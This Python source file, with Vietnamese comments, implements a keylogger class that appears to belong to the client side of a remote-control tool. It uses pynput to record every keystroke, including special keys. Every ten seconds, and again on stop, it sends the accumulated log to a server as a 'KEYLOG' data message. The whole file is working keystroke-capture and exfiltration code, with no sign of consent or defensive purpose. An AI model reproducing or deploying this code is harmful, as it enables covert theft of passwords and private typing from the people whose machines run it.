# client/keylogger.py
from pynput import keyboard
import threading
import time
from common.protocol import create_message


class KeyLogger:
    def __init__(self, client_id, send_func):
        self.client_id = client_id
        self.send_func = send_func  # Hàm gửi message về server
        self.log = ""
        self.running = False
        self.listener = None
        self.send_thread = None

    def on_press(self, key):
        try:
            self.log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                self.log += " "
            elif key == keyboard.Key.enter:
                self.log += "\n"
            elif key == keyboard.Key.tab:
                self.log += "\t"
            else:
                self.log += f"[{key.name}]"

    def start(self):
        if self.running:
            return
        self.running = True
        self.log = ""
        self.listener = keyboard.Listener(on_press=self.on_press)
        self.listener.start()

        # Gửi log mỗi 10s
        def send_loop():
            while self.running:
                time.sleep(10)
                if self.log.strip():
                    msg = create_message("DATA", "KEYLOG", {"log": self.log}, self.client_id)
                    self.send_func(msg.encode('utf-8'))
                    self.log = ""
        self.send_thread = threading.Thread(target=send_loop, daemon=True)
        self.send_thread.start()
        print(f"[KEYLOGGER] Đã bắt đầu ghi phím cho {self.client_id}")

    def stop(self):
        if not self.running:
            return
        self.running = False
        if self.listener:
            self.listener.stop()
        if self.log.strip():
            msg = create_message("DATA", "KEYLOG", {"log": self.log}, self.client_id)
            self.send_func(msg.encode('utf-8'))
        print(f"[KEYLOGGER] Đã dừng cho {self.client_id}")